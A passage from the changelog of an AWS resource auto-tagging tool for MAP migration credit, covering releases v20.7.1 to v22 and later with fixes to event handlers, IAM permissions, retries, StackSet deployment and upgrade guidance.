> **Multi-account:** `upgrade.sh` is **safe but does not enable centralization** — the new parameter isn't in existing stack instances, so accounts keep per-account topics (with the CT6-003 fix once instances update). To get centralized alerts on an existing org deployment, a **full redeploy is required (`delete.sh` + `deploy.sh`)** — re-running `deploy.sh` alone is NOT sufficient: the surviving management stack absorbs the update without re-driving the StackSet parameters (the known CT6-004 no-op path).

**Added:**

- **Upgrade flow re-enabled in the configurator UI.** Customers can now select "Update to latest template version" to generate an `upgrade.sh` that upgrades Lambda code, EventBridge rules, and IAM permissions without re-entering scope configuration. The script uses `UsePreviousValue=true` for all existing CloudFormation parameters, creates a change-set preview for single-account stacks (requires confirmation before executing), and shows a dry-run summary for StackSets. Includes a pre-#95 guard that refuses in-place upgrade on legacy stacks lacking the `ScopedAccountIds` parameter (delete + redeploy required for those).

**Upgrade guidance for release authors (include in every release note):**

> **Upgrade-safe** (use `upgrade.sh` OR re-run `deploy.sh`): Releases that only add new service coverage — no new CloudFormation parameters introduced.
>
> **Full redeploy required** (delete + `deploy.sh`): Releases that introduce new CloudFormation parameters or structural template changes. Stated explicitly in the release note when applicable.

**Fixed:**

- **Multi-region single-account deploy no longer collides on the staging bucket.** The S3 template-staging bucket was named `auto-map-tagger-{account-id}` (account only). Because the generated template exceeds the 50 KB inline limit, every deploy stages through S3, and a single-account deploy to 2+ regions had the second region's `head-bucket` find the first region's bucket, mismatch on location, and hard-fail that region (`DEPLOY_STATUS=FAILED`). The bucket name is now region-qualified — `auto-map-tagger-{account-id}-{region}` — across `deploy.sh`, `delete.sh`, and the editor/upgrade script, so each region stages independently. Reported by a partner (Megazone) internal test.
  - **Back-compat:** a bucket created by a pre-fix deploy is named without the `-{region}` suffix; the new `delete.sh`/upgrade script looks for the region-qualified name and will not auto-remove the old one. Delete the stale `auto-map-tagger-{account-id}` bucket manually (it is idle once templates upload under the new name). No dual-scheme delete logic was added (most deploys are fresh).
  - On a single-account multi-region deploy failure, the EXIT-trap cleanup removes only the last region's staging bucket (unchanged single-bucket behavior in spirit).

**Added:**

- **us-east-1 advisory warning in the configurator.** When the selected deploy regions omit `us-east-1`, a non-blocking warning notes that global services (CloudFront, Route 53, Global Accelerator, Network Firewall, Direct Connect, App Mesh, Cloud Map) only emit CloudTrail events in us-east-1 and will go untagged. We do **not** force us-east-1 — this is guidance only. Localized across all 7 UI languages.
- **Regression test** (`tests/unit/deploy-script.test.js`) asserting the generated deploy script's staging-bucket name is region-qualified, locking in the multi-region fix.

---

## v22 — Decoupled Build + Simplified Recovery Model

### v22.0.0 — 2026-06-12

MAJOR. Retroactive release covering PRs #89–#100 (merged 2026-05-06 through 2026-05-22). Three breaking changes; customers should regenerate `deploy.sh` from the configurator and read the upgrade notes below.

**Breaking:**

- **Source decoupling (PR #89, #91).** The repository no longer carries a hand-maintained `map2-auto-tagger-optimized.yaml` monolith. The deployable YAML and `configurator.html` are generated from modular sources (`src/js/services/*.js`, `src/js/deploy/template-*.js`, `src/templates/lambda-handler.py`) via `npm run build`. CI rebuilds from `src/` on every PR and fails if committed artifacts are stale. Forks that patched the YAML directly must re-apply changes against `src/`. Eliminates the YAML/configurator drift class (F012) by construction. Developer guide: `docs/DEVELOPMENT.md`.
- **Reconciliation Lambda removed (PR #95).** The nightly reconciliation sweep (introduced v20.5.0) is gone — the real-time tagger with SQS buffering (14-day retention, 5 retries × 180s) is the sole tagging path. Rationale: reconciliation risked mass-tagging damage when SSM config was wrong (e.g., after a scope blow-out) for minimal incremental value. **Operational consequence: DLQ events no longer self-heal.** Resources whose provisioning exceeds the 900s retry budget — notably AWS Managed Microsoft AD (25–45 min in `Creating`) — exhaust retries into the DLQ and must be redriven manually once provisioning completes. The DLQ alarm still fires. See LIMITATIONS.md "Long-provisioning resources."
- **Edit and Upgrade configurator flows disabled (PR #97, #98, #99).** Both had critical bugs: Upgrade reset `scoped_account_ids` to `["ALL"]` when upgrading from templates that predate the new CFN parameters; Edit's sed-on-template approach is incompatible with the `!Sub`-based SSM config. Day-2 account add/remove is now done via CloudShell `update-stack-set` parameter updates (single-line commands in INSTRUCTIONS.md). Template upgrades are delete-and-redeploy.

**Changed:**

- **SSM MapConfig built from CFN parameters (PR #95).** `ScopedAccountIds`, `ScopedVpcIds`, and `TagNonVpcServices` are now CFN parameters referenced via `!Sub`, replacing values baked in by JS template literals. Stack updates with `UsePreviousValue=true` preserve the customer's real scope instead of overwriting it with placeholders.
- **AutoDeployment always enabled (PR #93).** StackSet auto-deployment is unconditional — accounts joining a scoped OU automatically receive the tagger. Supersedes the v20.2.0 conditional (ALL-scope-only) behavior.
- **CloudFormation stacks no longer tagged (PR #92).** CFN is not on the MAP Included Services List; tagging stacks created confusion about credit-earning resources. Also replaced `MAP_Included_Services_List.pdf` with maintainable `docs/MAP_included.md`.
- **MPE ID length limit removed (PR #94, #96).** Validation caps removed across configurator flows and locales; CFN `MpeId` `MaxLength` raised 20 → 44. Real production MPE IDs exceeded the old limit and were silently rejected.

**Added:**

- **FSx for NetApp ONTAP volume tagging (PR #100).** `CreateVolume` event added to the FSx handler — ONTAP volumes are tagged, not just filesystems.
- **CloudFront `CreateDistribution` handler (PR #96).** Extracts the distribution ARN via the case-insensitive `aRN` key in CloudTrail responseElements.

**Fixed (PR #96, CT5 chaos-test findings — 708 tests, 25 phases):**

- SSM config cache invalidated on fetch failure, so the next invocation retries immediately instead of serving the failure for the 60s TTL (CB4).
- Delete-flow log-group guard: no more non-zero exit when `describe-log-groups` returns empty (CB1).
- Per-failure SNS publish removed (alert floods during burst failures); investigation now via the CloudWatch Logs Insights query embedded in the DLQ alarm description.

**Fixed (PR #102, caught by the 2026-06-12 E2E run):**

- **Kinesis silent tag loss — CloudTrail resources-array ARN validation.** AWS began populating a `resources` array on Kinesis `CreateStream` events with a malformed ARN (stream name in the account-ID field, literal `null` as the resource name). The generic resources-array scan in `extract_arn()` trusted it verbatim, so every Kinesis Data Stream failed `AddTagsToStream` with ResourceNotFoundException and was classified permanent-ignorable — a silent MAP tag loss with no DLQ entry and no alert. New `_is_wellformed_arn()` gate rejects structurally invalid ARNs (account field must be empty or 12 digits; resource part must not be `null`) so malformed entries fall through to the dedicated per-service handlers. Keyspaces (the original consumer of the resources-array path) is unaffected. Live-verified on the E2E account. This was an AWS-side event-shape change, not a regression — May-era events carried `resources: null`.

---

## v21.0.7 — 2026-05-01

PATCH. Two correctness fixes for VPC-scope and StackSet cross-region deployments.

- **PreflightLogGroup orphan race fix.** Removed the explicit `PreflightLogGroup` CloudFormation resource. On StackSet delete+redeploy with the same MPE ID, the Custom Resource Delete handler wrote CloudWatch logs *after* CFN deleted the log group, creating an orphan that blocked subsequent deploys with `AlreadyExists`. CloudWatch now auto-creates the log group on Lambda invocation — no explicit resource needed. Root cause of the MA8-use1 cross-region StackSet failure.

- **VPC-scope reconciliation leak + `tag_non_vpc_services` fix.** Added a `_VPC_BOUND` service set (22 service prefixes: ec2, rds, elasticache, etc.) to `is_in_scope`. When `vpc_id` is unresolvable and `tag_non_vpc_services` is `true`, VPC-bound services now return `False` (fail closed) while genuinely non-VPC services (S3, SQS, Lambda, etc.) return `True`. Prevents the daily reconciliation from converting VPC scope into account scope — the reconciliation's synthetic events have no VPC context, so without this check every RGTA-returned resource was re-tagged regardless of VPC membership. Also restores the `tag_non_vpc_services` toggle in the standalone YAML (v21.0.5 PR #83 had removed it entirely).

- **Documentation fixes (PR #87).** Corrected 16 inaccuracies: added `agreement_end_date` and `tag_non_vpc_services` to all SSM JSON examples, fixed claim that `tag_non_vpc_services` was UI-only (it is read at runtime), corrected LIMITATIONS.md on standalone YAML AgreementEndDate, documented `_VPC_BOUND` reconciliation behavior, updated handler count to 154, added Reconciliation and Preflight Lambdas to deployment and cost tables.

---

## COVERAGE.md reset — 2026-04-26

Docs-only, no version bump. Full re-audit of `docs/COVERAGE.md` against the authoritative handler inventory from `.github/scripts/audit_handler_coverage.py --report` (148 explicit `event_name == ...` branches, 153 handler coverage points per the CI baseline) and the `AutoTaggerRole` IAM policy in `map2-auto-tagger-optimized.yaml`. Top-level finding: the v20.3.0–v20.5 doc had drifted across four ship cycles and was carrying claims that were known-broken at ship time (Keyspaces missing `cassandra:Alter`, Directory Service missing `Creating` transient marker — both now fixed per v20.6.4 / v20.8.1) plus claims with no backing handler and no IAM grant (Location Service, Supply Chain, AppConfig, VPC Lattice, Cloud Map HTTP namespaces). Surviving claims now have both a handler branch and the matching IAM action; ambiguous cases are flagged `**UNVERIFIED**` or `**KNOWN GAP**` rather than silently retained. Added a `Retraction history` section covering v20.3.0 Tier 1 MAP claims and the D7 VPC Lattice AccessDenied regression.

---

## v20 — Resilient SQS Pipeline + Open Source

### v20.9.5 — 2026-04-27

PATCH. Two items, both resilience/surface hygiene — no functional change for paths already working.

- **Native-API tag dispatch throttle retry (§1.81/§1.92).** Every native-dispatch branch in `tag_resource()` (S3, QuickSight, CloudFront, Route53, Kinesis, Firehose, APIGateway v1/v2, AutoScaling, SQS, MemoryDB, DAX, StorageGateway, IoT, Keyspaces, CloudHSM v2, Directory Service, Bedrock Agent, Global Accelerator, KinesisVideo) now wraps its single tag call in a shared `_retry_throttles()` helper matching the 4-attempt exponential-backoff pattern (1s → 2s → 4s → 8s, ±25% jitter) previously only wired on the RGTA fallthrough. Short throttles are absorbed in-invocation (~15s worst case) instead of burning one of the 5 SQS redeliveries (180s VT each) → ~15 min retry budget reclaimed for actually-unrecoverable failures. `THROTTLE_CODES` hoisted to module scope so both the native branches and the RGTA loop reference the same constant; duplicate definition inside the RGTA else-branch removed.
- **Configurator review-table XSS hardening (§1.94).** All four review-pane tables (editor, update, delete, main-deploy) now render customer-supplied values via `document.createElement` + `textContent` instead of `innerHTML` + template literal interpolation. The four sites previously interpolated free-form inputs (customer name, contact email, account IDs, VPC IDs) directly into HTML; the input regexes cap what a well-behaved user can type, but `configurator.html` is published publicly and the review pane should not execute arbitrary HTML/JS if a bypass is ever found. Out-of-scope innerHTML sites (`renderVersionHistory`, MPE/account input row scaffolds, `templateListEl` static rows, `btnDiv` / `deployHint`) are left untouched — they build from i18n strings and already-regex-constrained values.

### v20.9.4 — 2026-04-27

Hotfix bundle. PATCH. No behavior changes for already-working paths; closes five latent bugs that were silently losing MAP credit or generating false SNS alerts, plus one docs-correctness fix.

- **CloudHSM v2 event source mismatch (§1.99b).** Handler checked `event_source == 'cloudhsmv2.amazonaws.com'`, but the real CloudTrail eventSource is `cloudhsm.amazonaws.com` — the `v2` only appears in the boto3 service name (`boto3.client('cloudhsmv2')`), not in CloudTrail. Every CloudHSM v2 cluster and HSM created since v20.3.0 was silently skipped at ARN extraction. Live-confirmed 2026-04-27 on 586009411781 (cluster `cluster-c4o3l6l5nno` sat UNINITIALIZED for 7 min with zero tag events). Fixed at both CreateCluster and CreateHsm branches; the `cloudhsmv2` boto3 client for the actual TagResource call is unchanged.
- **NAT Gateway response-wrapper unwrap (§1.50).** `CreateNatGateway` handler tried top-level `resp.get('natGateway')` / `resp.get('natGatewayId')`, but CloudTrail wraps EC2 responses in `<EventName>Response` (the same wrap the sibling handlers — CreateNetworkAcl, CreateLaunchTemplate, CreateTransitGateway, CreateVpnGateway, CreateRouteTable — already unwrap). Refactored to the matching pattern: `resp.get('natGateway', {})` then `resp['CreateNatGatewayResponse'].get('natGateway', {})` fallback.
- **AWS Batch `batch:TagResource` IAM (§1.27).** AWS Batch job queues, compute environments, and job definitions fell through to RGTA dispatch, which AWS routes to `batch:TagResource` per the service-authorization matrix. The action was missing from `AutoTaggerRole.ServiceSpecificTagging` — every tag call returned AccessDenied. Added in the Compute section of the IAM policy, in `.github/sync/tagging-permissions.txt` (canonical), and in `TAGGING_PERMISSIONS` in `configurator.html`. `batch` has no native-dispatch handler in the Lambda (events route through the RGTA fallthrough), so no row was added to `NATIVE_IAM_REQUIREMENTS` in `generate_iam.py`.
- **ElastiCache transient marker (§1.101).** ElastiCache returns `"<resource> is either not present or not available"` during the provisioning race between `CreateCacheCluster` and the tag API's view of the cluster state. Classifier previously routed this to `permanent_actionable` → false SNS alert + event to EventDLQ. Added `'is either not present or not available'` to `_TRANSIENT_MARKERS`; SQS redelivery (5 × 180s = 900s) succeeds once the cluster settles.
- **SSM "concurrently modified" transient marker (§1.44).** SSM raises `ConcurrentUpdateException` with `"concurrently modified"` during parallel `PutParameter` bursts — e.g. customer automation rotating config keys concurrently with the tagger. Added `'concurrently modified'` to `_TRANSIENT_MARKERS`; retry after SQS redelivery resolves.
- **COVERAGE.md CloudFormation row removed (§1.100).** Stack resources do not earn MAP credit — CloudFormation is NOT on the MAP Included Services List (6 April 2026 edition). The "CloudFormation | Stacks, StackSets | RGTA" row under Management & Governance was a false claim. Removed the row; added a retraction-history entry explaining the distinction. The `cloudformation:TagResource / UpdateStack / UpdateStackSet / ListStacks` IAM actions stay in the Lambda role — they are used for internal CFN TagResource routing (AWS auth matrix maps `tag:TagResources` on stacks through `UpdateStack`) and the peer-tagger detector at cold start (§1.108), not for earning MAP credit on customer stacks.

### v20.9.3 — 2026-04-26

- **`TrickleFailureAlarm` CloudWatch alarm.** Catches slow-rate `permanent_actionable` tagging failures that the per-minute `TaggerErrorAlarm` misses. Fires when ≥6 of the last 24 hourly buckets each contain ≥1 `TagFailureByClass{ErrorClass=permanent_actionable, MpeId=…}` datapoint. Catches IAM drift / unhandled resource types while ignoring one-off transients.
- **`InvalidInstanceID.Malformed` carve-out in `RunInstances` volume resolution.** `extract_arns_multi` now fails fast on this error instead of burning the 30s `describe_instances` retry budget. The raised `ClientError` propagates through `_process_event`, the classifier routes it to `permanent_actionable`, and an SNS alert fires. `InvalidInstanceID.NotFound` is unchanged (stays in `PERMANENT_IGNORABLE_MARKERS` — instance may still be materializing).
- **Removed dead duplicate Glue `CreateTable` branch in `extract_arn`.** The first occurrence (early-check above the resources-array scan) already returned the table ARN; the later `elif` at the same location was unreachable dead code.
- **SKIPPED `${AWS::URLSuffix}` polish.** Grepped every `amazonaws.com` occurrence in the YAML — all are either IAM service principals (which CFN resolves per-partition on its own) or inside `ZipFile: |` Python code, not `!Sub` expressions. No CFN `!Sub` strings needed replacement.
- **SKIPPED Neptune/DocDB comment removal.** The comment at the `CreateDBCluster`/`CreateDBInstance` + `rds.amazonaws.com` no-op `elif` documents live behavior (Neptune/DocDB share the RDS event source and are already handled by the existing RDS branches). Not dead; kept.

### v20.9.2 — 2026-04-26

- **`get_config()` fails closed on SSM unreachability.** Wraps `ssm.get_parameter` + JSON parse in try/except; on failure logs `CONFIG_UNREACHABLE` and returns a safe-default config with `mpe_id=None`. `is_in_scope` hard-rejects that state, so nothing tags until the next TTL refresh succeeds. Prior behavior let one transient SSM hiccup DLQ an entire burst.
- **Whitespace-strip on SSM config lists.** `scoped_account_ids` and `scoped_vpc_ids` are `.strip()`-ed on config parse; empty elements dropped. CFN `CommaDelimitedList` strips on deploy, but SSM-stored config may carry customer-edit whitespace.
- **Empty-`mpe_id` guard in `is_in_scope`.** Returns False at the scope-decision entry point if `config.mpe_id` is falsy (§1.3 defense-in-depth).
- **`agreement_start_date` strptime cross-check in `is_in_scope`.** CFN `AllowedPattern` is already strict, but `2026-02-31` passes the regex and fails `strptime`; logs `CONFIG_INVALID_AGREEMENT_DATE` and returns False. Additive — the CFN regex is unchanged (§1.129 class).
- **`MpeId` CFN parameter `MaxLength: 20`.** The existing `^mig[a-zA-Z0-9]+$` pattern had no length cap; real MPE IDs are `mig` + 10–13 chars, so 20 is well above real usage and prevents an absurdly long ID from leaking into log group names or SSM parameter paths.

### v20.9.1 — 2026-04-26

- **TRANSIENT_MARKERS expansion.** Added `OperationAborted`, `conflicting conditional operation` (S3 409 concurrent-op), `SnapshotCreationPerVolumeRateExceeded` (EC2 per-volume burst ceiling), and `Throttling.User` (EC2/STS throttle variant). Prior classifier routed these retry-eligible failures to `permanent_actionable` → false SNS alerts during normal burst conditions that resolve on SQS redelivery.
- **PERMANENT_IGNORABLE for Bedrock system-defined inference profiles.** `CreateInferenceProfile` fires for both application profiles (taggable) and system-defined profiles (tag API returns "System-defined Inference Profile is not taggable"). Silently ack the system ones via CW metric while continuing to tag application profiles from the same event — NOT added to `IGNORE_EVENTS`, which would skip both.

### v20.9.0 — CFN Custom Resource preflight + support contract (§1.108, plan-PR #59)

MINOR. Closes the §1.108 temporal race — the specific collision case that the configurator's `deploy.sh` preflight cannot catch because `deploy.sh` doesn't run for StackSet `AutoDeployment: True` provisioning into newly-joined OU accounts. PR #60 (v20.8.0) added a runtime alarm for this case but did not prevent the tagging. This PR makes CFN itself refuse to provision the tagger Lambda when a peer tagger already exists with overlapping scope in the same account+region.

**`PreflightFunction` + `Custom::PeerTaggerPreflight` resource.** New Lambda resource invoked by a CFN Custom Resource before `AutoTaggerFunction` is created. Implementation (~90 LOC inline Python):

- Paginates `cloudformation:ListStacks` for `map-auto-tagger-mig*` in this account+region (same pattern as the PR #60 runtime detector).
- For each peer stack, reads its SSM config (`/auto-map-tagger/<peer_mpe>/config`) and classifies scope overlap across the five cases the configurator preflight already handles: `account/ALL × account/*`, `account/[list] × account/[list]`, `account × vpc` (both directions), `vpc/[list] × vpc/[list]`.
- On detected overlap: returns `FAILED` with every conflicting stack name, peer MPE, and specific reason — which CFN surfaces as `Received response status [FAILED]` in the stack events.
- `AutoTaggerFunction` has `DependsOn: PreflightTrigger`, so FAILED → stack rolls back → no tagger Lambda is ever provisioned in the contaminated account. The existing peer Lambda is untouched.

**Fail-open on internal error.** Any exception inside the Custom Resource handler (throttle / IAM propagation / region transient) returns `SUCCESS` with the exception class + message in `Reason`. A transient AWS condition never blocks a legitimate deploy. PR #60's `PeerTaggerDetectedAlarm` remains as the second backstop if fail-open lets a real conflict through.

**Only fires on `Create`.** `Update` and `Delete` are no-ops. Updates don't add a peer Lambda (the tagger already exists); Delete is tear-down. This matches the semantics of preflight — it guards stack provisioning, not lifecycle.

**New IAM role `PreflightRole` with three statements:**

- `cloudformation:ListStacks` on `*` (no resource-level IAM per AWS auth matrix).
- `ssm:GetParameter` scoped to `arn:aws:ssm:<region>:<account>:parameter/auto-map-tagger/*/config`.
- CloudWatch Logs write scoped to this account+region.

**What this doesn't do.** It doesn't prevent contamination if the customer already has two tagger stacks at the moment v20.9.0 upgrades into one of them (preflight runs on Create, not Update, so an upgrade proceeds even with a pre-existing peer). The runtime detector from PR #60 still surfaces that case via `PeerTaggerDetectedAlarm`. Customers with existing conflicts should run the ship-recommended cleanup (delete one of the stacks, narrow scope on the other) before upgrading.

**Operator signal.** Unlike PR #60's CloudWatch alarm path, a preflight-blocked StackSet deployment shows up as `CREATE_FAILED` in the StackSet instances view of the CFN console, with the Custom Resource's `Reason` string (peer stack name + MPE + conflict reason) directly visible. No SNS subscribers needed.

### Support contract (docs)

`docs/LIMITATIONS.md` now states explicitly that direct `aws cloudformation create-stack` against `map2-auto-tagger-optimized.yaml` is unsupported. The customer-facing contract is: generate `deploy.sh` from `configurator.html`, run `deploy.sh`. Direct-YAML usage bypasses all preflight checks and has reproducibly surfaced bugs that don't occur through the configurator path. Bugs reported against direct-YAML usage will be closed with a request to reproduce via the configurator.

---

### v20.8.1 — Directory Service transient markers (§1.98)

PATCH. Adds `'Directory Status: Creating'` and `'not supported for directories in this state'` to the `TRANSIENT_MARKERS` set in both `map2-auto-tagger-optimized.yaml` and `configurator.html`. Directory Service resources (MS AD and Simple AD, created via `CreateDirectory` / `CreateMicrosoftAD`) spend 5–10 min (Simple AD) or 25–45 min (MS AD) in the `Creating` state after CloudTrail fires the create event. Tagging during that window returns

> "The operation is not supported for directories in this state. Directory Status: Creating"

Before this patch, the three-path classifier (v20.4.0) routed that message to `permanent_actionable` → SNS alert on every AD creation, because the substring didn't match any existing transient marker. After the patch:

- **Simple AD** — transient retries succeed within the 5 × 180s = 900s SQS redelivery budget. The tag lands correctly; no customer action needed.
- **MS AD** — transient retries exhaust before the 25–45 min provisioning window completes. Exhausted retries land in `EventDLQ` *without* generating a false `permanent_actionable` SNS alert. The `ReconciliationFunction` (v20.5.0) catches the untagged directory on its next nightly sweep and tags it then.

This is a documented Tier 1 MAP service whose credit-loss was the v20.3.0 regression headline. Keyspaces (§1.99) was closed in v20.6.4 by adding `cassandra:Alter` IAM; CloudHSM v2's equivalent §1.99-class bug remains deferred pending a direct-deploy smoke (untested since PR #25).

No template shape change, no IAM change, no new CFN resources — pure classifier tuple extension.

---

### v20.8.0 — BatchSize 1→10 + peer-tagger detection (plan-PR #57)

MINOR. Two architectural changes closing the Phase 16 "burst × stack-count amplification" class (§1.123, §1.124, §1.125, §1.131) and adding surface for the still-open §1.108 cross-Lambda contamination case. Shipped as MINOR because the runtime batching shape is observable to customers (new SQS invocation pattern, new CloudWatch metric) and the new IAM action `cloudformation:ListStacks` is customer-visible in the Lambda policy.

**BatchSize 1 → 10 + `ReportBatchItemFailures` (§1.123, §1.124, §1.125, §1.131).** Phase 16 overnight chaos run measured the Lambda drain rate at **1.3 messages/second per function** with the prior `BatchSize: 1` setting — a single 15,215-resource burst produced a **2.8-hour backlog** per tagger. With 7 taggers active in a shared account (Phase 16 Test 4), 15K creates amplified to 91K queued messages. The fix raises BatchSize to 10 with `FunctionResponseTypes: [ReportBatchItemFailures]`: each invocation now processes up to 10 SQS records at a time, and only records that classify as `transient` or `permanent_actionable` are returned in the `batchItemFailures` list for SQS redelivery. `permanent_ignorable` records (resource deleted between create and tag) are acked via omission, preserving the existing three-path classifier semantics. `MaximumBatchingWindowInSeconds: 5` lets batches fill under steady load without adding latency on idle queues. Per-record error handling is preserved by a `_process_event(eb_event, config)` helper that the batch-aware `handler()` calls once per record. Drain rate is expected to rise ~10× (to ≥10 msg/s per Lambda) — a follow-up Layer 2 `burst-scalability` test will measure this directly.

**Runtime peer-tagger detection (§1.108 partial).** The configurator's Class-2 scope-intersection preflight (PR #24) and Q3 Option D deploy-time preflight (PR #38) hard-fail on overlap at `deploy.sh` runtime. But when a customer's account receives a peer tagger via **StackSet `AutoDeployment: True`** into a newly-joined OU account, `deploy.sh` never runs — the CFN StackSet engine creates the stack instance directly. Phase 16 Test 5 confirmed the silent failure mode: linked3 had `migbfltest1` (own deploy) + `migph2stack01` (StackSet-provisioned) → **0/50 resources** tagged with `migbfltest1`. New cold-start detector paginates `cloudformation:ListStacks` for `map-auto-tagger-mig*` prefix, logs a WARN line for any peer MPEs found, and emits `MapAutoTagger/PeerTaggerDetected` CloudWatch metric with `MpeId` + `PeerMpeId` dimensions. New `PeerTaggerDetectedAlarm` → existing `AlertTopic`, so customers with a subscriber (PR #34) get notified within ~1 hour of a peer appearing. This detector does **not** prevent contamination — the architectural routing fix is plan-PR #59 (blocked on design decision). It surfaces the condition so customers can react before a MAP finance audit does. Detector wraps all I/O in `try/except` — a missing `cloudformation:ListStacks` grant or regional throttle never blocks Lambda cold start.

**IAM + CW additions.** New `cloudformation:ListStacks` grant in `AutoTaggerRole` (read-only, no resource-level IAM per AWS auth matrix — scope is implicitly the caller's account). Existing `cloudwatch:PutMetricData` grant on `MapAutoTagger` namespace covers the new metric. Canonical `tagging-permissions.txt` + `generate_iam.py` `NATIVE_IAM_REQUIREMENTS` both updated so the IAM Completeness Layer 1 gate catches future drift.

**New Layer 1 gate: `batchsize-floor`.** Regression guard enforcing `EventQueueMapping.BatchSize >= 10` and `ReportBatchItemFailures` present in both YAML and the configurator's inline template. Our E2E creates ~50 resources, so a silent revert to `BatchSize: 1` would not surface through Layer 2. Lives at `.github/scripts/lint_batchsize_floor.py`, wired into `.github/workflows/lint.yml` as a new required check (run on every PR).

**What this PR does NOT change.** The EventBridge rule stays as-is (§1.127 date-filter was deemed infeasible cleanly — EventBridge patterns don't support date-string comparison). Plan-PR #57 sub-fix (c) "pre-deploy multi-tagger detector" is already shipped via PR #24 + PR #38 at the configurator layer; this PR adds the runtime half as a defense-in-depth layer rather than duplicating the deploy-time logic. Plan-PR #43b (allowlist removal) stays deferred.

---

### v20.7.3 — Post-refactor handler gaps (plan-PR #53)

PATCH. Bundle of 6 service-specific handler fixes, mostly runtime correctness bugs where the handler produced an ARN that RGTA silently rejected. Partial collapse from the original plan-PR #53 scope — PR #43a's suffix-match absorbed the generic `*Arn` field-name gap, leaving these service-specific edge cases.

**§1.83 — CloudWatch Dashboard ARN region.** `PutDashboard` handler emitted `arn:aws:cloudwatch:<region>:<acct>:dashboard/<name>`, but AWS dashboards are account-global — the authoritative ARN has an **empty region** segment (`arn:aws:cloudwatch::<acct>:dashboard/<name>`). RGTA rejected the region-scoped form, so every `PutDashboard` event silently AccessDenied'd. Also switched the name-extraction to `ci_get` (camelCase `dashboardName` vs PascalCase `DashboardName` both appear in CloudTrail samples).

**§1.84 — Security Hub + DAX.** Two distinct fixes:
- `EnableSecurityHub` returns a null body, so the universal ARN scan had nothing to extract → `no_arn` skip. New handler constructs `arn:aws:securityhub:<region>:<acct>:hub/default` directly (hub name is always `default` in the only supported case per AWS docs).
- DAX's response extraction worked (`cluster.clusterArn`) but the tag_resource dispatch had no DAX branch, so every event fell through to RGTA. RGTA does NOT support DAX — `FailedResourcesMap` AccessDenied on every CreateCluster. New `:dax:` branch uses native `dax.tag_resource(ResourceName=arn, Tags=[…])`. IAM grant `dax:TagResource` was already present.

**§1.85 — Storage Gateway.** `ActivateGateway` handler added. `GatewayARN` field name in the response was caught by PR #43a's suffix-match fallback, but RGTA doesn't support Storage Gateway at all — new `:storagegateway:` branch in tag_resource uses native `storagegateway.add_tags_to_resource(ResourceARN=arn, Tags=[…])`. IAM grant `storagegateway:AddTagsToResource` was already present.

**§1.86 — CloudWatch Logs Insights QueryDefinition.** `PutQueryDefinition` handler constructed `arn:aws:logs:<region>:<acct>:query-definition:<id>`, an ARN shape that RGTA + native tagging both reject (documented in MAP_TAGGING_GAP_ANALYSIS.md). Generated SNS alarm noise on every QueryDefinition creation. Moved to IGNORE_EVENTS; dead handler removed.

**§1.87 — Service Discovery HTTP Namespace.** `CreateHttpNamespace` returns only an `operationId`; resolving to an ARN requires an async `DescribeOperation` poll that could take minutes — well past the SQS 180s visibility window. Handler previously returned `None` with a TODO. Moved to IGNORE_EVENTS.

**CI: `generate_iam.py` extended.** `NATIVE_IAM_REQUIREMENTS` now covers `dax` and `storagegateway`, so the IAM Completeness Layer 1 check catches future drift in these native-dispatch branches.

**Handler coverage baseline regenerated.** 106/153 (unchanged percentage). The two new handlers (`ActivateGateway`, `EnableSecurityHub`) are added as `UNCOVERED` in the baseline with justification — both require dedicated E2E fixtures that don't fit the current Layer 2 budget (Storage Gateway needs an on-prem appliance or VPC-endpoint harness; Security Hub is a global service with side-effect enablement). Tracked as follow-up.

---

### v20.7.2 — D7-D13 docs + IAM + IGNORE_EVENTS (plan-PR #56)

PATCH. Closes D7, D8, D9, D11, D12, D13 from the plan's docx series. D10 already landed in GH #32.

**D7 — VPC Lattice coverage actually backed.** COVERAGE.md claims "VPC Lattice: Service networks via RGTA" but the YAML IAM policy was missing `vpc-lattice:TagResource`. RGTA dispatches to the underlying service's TagResource API — without the grant, every `CreateServiceNetwork` event AccessDenied'd silently through the RGTA fallthrough. Added `vpc-lattice:TagResource` to YAML `ServiceSpecificTagging` + canonical list. Configurator's inline Lambda already had it.

**D8 — Bedrock AgentCore ghost claim removed.** OVERVIEW.md line 97 listed Bedrock AgentCore among AI/ML coverage, but there's no standalone handler (AgentCore support is in the configurator inline Lambda but not the distributable YAML). Removed the claim; it will return when plan-PR #55 ships the dedicated handler.

**D9 — Cost table completeness.** OVERVIEW.md cost table added SQS ($0, within free tier) and SNS ($0, alarm-only) rows. Lambda + EventBridge + CloudTrail + SSM rows unchanged. Total-per-account figure unchanged.

**D11 — API Gateway API Key handler removed → IGNORE_EVENTS.** The handler at YAML:1388 constructed `arn:aws:apigateway:{region}::/apikeys/{id}`, an ARN shape that RGTA + native tagging both reject (documented in MAP_TAGGING_GAP_ANALYSIS.md). Every `CreateApiKey` event generated a tagging failure and SNS alarm noise. Moved to `IGNORE_EVENTS` and deleted the dead construction branch.

**D12 — v20.3.0 CHANGELOG retraction note.** v20.3.0 shipped Tier 1 MAP service claims (Keyspaces, DS, CloudHSM) with two live-broken handlers (§1.98 MS AD TRANSIENT_MARKERS gap, §1.99 Keyspaces missing `cassandra:Alter`). Added a retraction note to the v20.3.0 entry pointing at the v20.5.1 / v20.6.4 fixes so customers reading back through the changelog don't miss that v20.3.0–v20.6.3 were broken for those services.

**D13 — INSTRUCTIONS upgrade dual-Lambda warning.** INSTRUCTIONS.md's "Upgrading from a Previous Version" section described only the pre-v19 migration path; recommended flow for v19+ is in-place via `upgrade.sh` (no dual-Lambda window). For the legacy migration path, added an explicit warning about the 2-5 minute window where both the old and new Lambdas process events, plus a mitigation note (pause resource creation during migration).

**Bonus fix: sync-check IAM regex.** Discovered while verifying D7 — the `re.findall(r"'([\w]+:[\w]+)'", ...)` patterns in `sync-check.py` didn't match hyphens in service prefixes, so 11 hyphenated actions (`vpc-lattice:*`, `resource-explorer-2:*`, `sms-voice:*`, `network-firewall:*`, `redshift-serverless:*`, etc.) were invisible to the drift check. Widened to `[\w-]+:[\w]+`.

---

### v20.7.1 — Handler case-sensitivity (plan-PR #51)

PATCH. Closes §1.91 Redshift, §1.97 Kendra CreateIndex, §1.103 Elastic Beanstalk CreateApplication — three live-confirmed silent-miss handlers where CloudTrail emits camelCase response field names while the handler was written against the boto3 SDK PascalCase shape.

